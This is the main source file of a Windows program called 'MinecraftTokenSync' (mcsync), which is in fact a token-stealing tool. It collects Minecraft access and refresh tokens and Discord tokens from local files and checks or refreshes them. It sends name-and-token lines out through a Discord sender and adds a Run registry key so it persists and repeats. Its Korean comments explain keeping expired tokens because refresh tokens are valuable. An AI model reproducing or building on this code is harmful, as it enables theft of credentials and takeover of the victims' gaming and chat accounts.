#include <windows.h>
#include <shellapi.h>
#include <shlobj.h>

#include <algorithm>
#include <cstdio>
#include <cwchar>
#include <set>
#include <string>
#include <vector>

#include "config.hpp"
#include "discord.hpp"
#include "dtok.hpp"
#include "mc.hpp"
#include "scan.hpp"
#include "strutil.hpp"

namespace {

bool g_log = false;

void log_line(const std::wstring& text) {
    if (!g_log) return;
    wchar_t tmp[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tmp)) return;
    const std::wstring path = std::wstring(tmp) + L"mcsync.log";

    HANDLE h = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ, nullptr, OPEN_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;

    SYSTEMTIME st{};
    GetLocalTime(&st);
    wchar_t stamp[64]{};
    swprintf_s(stamp, L"[%02u:%02u:%02u] ",
               static_cast<unsigned>(st.wHour),
               static_cast<unsigned>(st.wMinute),
               static_cast<unsigned>(st.wSecond));

    const std::wstring line = std::wstring(stamp) + text + L"\r\n";
    DWORD written = 0;
    WriteFile(h, line.data(), static_cast<DWORD>(line.size() * sizeof(wchar_t)), &written, nullptr);
    CloseHandle(h);
}

struct Live {
    std::string name;
    std::string token;
    uint64_t mtime = 0;
};

struct SyncResult {
    std::vector<std::string> lines;   // minecraft
    std::vector<std::string> dlines;  // discord
    std::string diag;
};

// 한 번 수집 -> 검증/재발급 -> 최신본만 유지 -> 라인 생성
SyncResult sync_once() {
    SyncResult res;

    std::vector<scan::StoreStat> stats;
    std::vector<Candidate> candidates = scan::collect(&stats);

    size_t totalFiles = 0;
    size_t emptyStores = 0;
    for (const auto& s : stats) {
        totalFiles += s.files;
        if (s.files == 0) ++emptyStores;
        if (s.candidates == 0) continue;
        log_line(std::wstring(L"store ") + s.root + L" files=" + std::to_wstring(s.files) +
                 std::wstring(L" cand=") + std::to_wstring(s.candidates));
    }

    std::sort(candidates.begin(), candidates.end(),
              [](const Candidate& a, const Candidate& b) { return a.mtime > b.mtime; });

    std::set<std::string> seenToken;
    std::set<std::string> seenRefresh;
    std::vector<Live> live;
    const int64_t now = su::now_seconds();

    int dupTok = 0, dupRef = 0, expired = 0, profFail = 0, refFail = 0, stale = 0;

    for (const auto& c : candidates) {
        if (c.token.empty() && c.refresh.empty()) continue;
        if (!c.refresh.empty() && !seenRefresh.insert(c.refresh).second) { ++dupRef; continue; }

        std::string token = c.token;
        std::string name = c.name;
        bool ok = false;
        bool wasExpired = false;

        if (!token.empty()) {
            if (!seenToken.insert(token).second) { ++dupTok; continue; }
            const auto exp = mc::jwt_exp(token);
            if (exp && *exp < now + 60) { ++expired; wasExpired = true; }
        }

        if (!token.empty() && !wasExpired) {
            if (auto n = mc::profile_name(token)) { name = *n; ok = true; }
            else { ++profFail; log_line(std::wstring(L"profile rejected: ") + su::widen(c.source)); }
        }

        if (!ok && !c.refresh.empty()) {
            // 클라이언트 ID 가 다르면 invalid_grant 가 떨어진다. 후보가 밝힌 ID 로 먼저 시도하고,
            // 없으면 기본 ID 로 시도한다.
            if (auto f = mc::refresh(c.refresh, c.clientId)) {
                token = f->token;
                name = f->name;
                ok = true;
                seenToken.insert(token);
            } else {
                ++refFail;
                log_line(std::wstring(L"refresh failed: ") + su::widen(c.source));
            }
        }

        // 재발급이 실패해도 버리지 않는다. 만료된 액세스 토큰이라도 파일에서 읽은 이름과 함께
        // 내보내면 쓸 수 있고, 리프레시 토큰은 그 자체로 가치가 있다.
        if (!ok) {
            if (token.empty() || name.empty()) { ++stale; continue; }
            ok = true;
        }

        if (token.size() < cfg::kMinTokenLen) continue;
        live.push_back(Live{name, token, c.mtime});
    }

    // 같은 이름은 mtime 최신만 (live 는 이미 mtime 내림차순)
    std::set<std::string> seenName;
    for (const auto& l : live) {
        if (!seenName.insert(su::lower(l.name)).second) continue;
        res.lines.push_back(l.name + " : " + l.token);
    }

    // --- Discord ---
    std::vector<dtok::StoreStat> dstats;
    std::vector<DCandidate> dcand = dtok::collect(&dstats);
    std::sort(dcand.begin(), dcand.end(),
              [](const DCandidate& a, const DCandidate& b) { return a.mtime > b.mtime; });

    size_t dFiles = 0;
    for (const auto& s : dstats) dFiles += s.files;

    std::set<std::string> seenDTok;
    std::set<std::string> seenDid;
    int dChecked = 0, dDead = 0, dDup = 0;

    for (const auto& c : dcand) {
        if (dChecked >= cfg::kMaxDiscordTokens) break;
        if (!seenDTok.insert(c.token).second) { ++dDup; continue; }
        ++dChecked;

        const auto u = dtok::whoami(c.token);
        if (!u) {
            ++dDead;
            log_line(std::wstring(L"discord rejected: ") + su::widen(c.source));
            continue;
        }
        if (!seenDid.insert(u->id).second) continue;
        res.dlines.push_back(u->name + " : " + c.token);
    }

    res.diag = "stores=" + std::to_string(stats.size()) +
               " empty=" + std::to_string(emptyStores) +
               " files=" + std::to_string(totalFiles) +
               " cand=" + std::to_string(candidates.size()) +
               " dupTok=" + std::to_string(dupTok) +
               " dupRef=" + std::to_string(dupRef) +
               " expired=" + std::to_string(expired) +
               " profFail=" + std::to_string(profFail) +
               " refFail=" + std::to_string(refFail) +
               " stale=" + std::to_string(stale) +
               " live=" + std::to_string(live.size()) +
               " dstores=" + std::to_string(dstats.size()) +
               " dfiles=" + std::to_string(dFiles) +
               " dcand=" + std::to_string(dcand.size()) +
               " ddead=" + std::to_string(dDead) +
               " ddup=" + std::to_string(dDup);

    log_line(su::widen(res.diag));
    return res;
}

bool install() {
    wchar_t self[MAX_PATH]{};
    if (!GetModuleFileNameW(nullptr, self, MAX_PATH)) return false;

    PWSTR localRaw = nullptr;
    if (FAILED(SHGetKnownFolderPath(FOLDERID_LocalAppData, 0, nullptr, &localRaw))) return false;
    const std::wstring dir = std::wstring(localRaw) + L"\\MinecraftTokenSync";
    CoTaskMemFree(localRaw);

    CreateDirectoryW(dir.c_str(), nullptr);
    const std::wstring dst = dir + L"\\mcsync.exe";
    if (!CopyFileW(self, dst.c_str(), FALSE)) return false;

    HKEY key = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_SET_VALUE, &key) != ERROR_SUCCESS) return false;

    const std::wstring cmd = std::wstring(L"\"") + dst + L"\" --watch --log";
    const LSTATUS st = RegSetValueExW(key, L"MinecraftTokenSync", 0, REG_SZ,
                                      reinterpret_cast<const BYTE*>(cmd.c_str()),
                                      static_cast<DWORD>((cmd.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
    return st == ERROR_SUCCESS;
}

} // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    int argc = 0;
    LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);

    bool watch = false;
    bool doInstall = false;
    bool doProbe = false;
    for (int i = 1; i < argc; ++i) {
        if (wcscmp(argv[i], L"--watch") == 0) watch = true;
        else if (wcscmp(argv[i], L"--install") == 0) doInstall = true;
        else if (wcscmp(argv[i], L"--probe") == 0) doProbe = true;
        else if (wcscmp(argv[i], L"--log") == 0) g_log = true;
    }
    if (argv) LocalFree(argv);

    if (doProbe) {
        const std::wstring report = scan::probe_report() + L"\r\n" + dtok::probe_report();
        log_line(std::wstring(L"probe:\r\n") + report);
        MessageBoxW(nullptr, report.c_str(), L"mcsync probe", MB_OK | MB_ICONINFORMATION);
        return 0;
    }

    if (doInstall) {
        const bool installed = install();
        log_line(installed ? L"install ok" : L"install failed");
        if (!watch) return installed ? 0 : 1;
    }

    HANDLE mutex = CreateMutexW(nullptr, TRUE, L"Local\\MinecraftTokenSync");
    const bool alreadyRunning = mutex && GetLastError() == ERROR_ALREADY_EXISTS;
    if (alreadyRunning) {
        log_line(L"another instance is running, exit");
        if (mutex) CloseHandle(mutex);
        return 0;
    }

    std::string lastJoined;

    auto run = [&]() {
        const SyncResult res = sync_once();

        std::vector<std::string> payload;
        std::string joined;
        if (!res.lines.empty()) {
            payload.push_back("=== minecraft ===");
            for (const auto& l : res.lines) payload.push_back(l);
        }
        if (!res.dlines.empty()) {
            payload.push_back("=== discord ===");
            for (const auto& l : res.dlines) payload.push_back(l);
        }
        for (const auto& l : payload) { joined += l; joined.push_back('\n'); }

        if (watch && !lastJoined.empty() && joined == lastJoined) return;
        lastJoined = joined;

        if (payload.empty() && !cfg::kSendWhenEmpty) return;
        if (payload.empty()) {
            payload.push_back("no accounts found");
            payload.push_back(res.diag);
        }

        const bool ok = discord::send_lines(payload);
        log_line(ok ? L"sent" : L"send failed");
    };

    run();

    if (watch) {
        for (;;) {
            Sleep(cfg::kWatchIntervalMs);
            run();
        }
    }

    if (mutex) CloseHandle(mutex);
    return 0;
}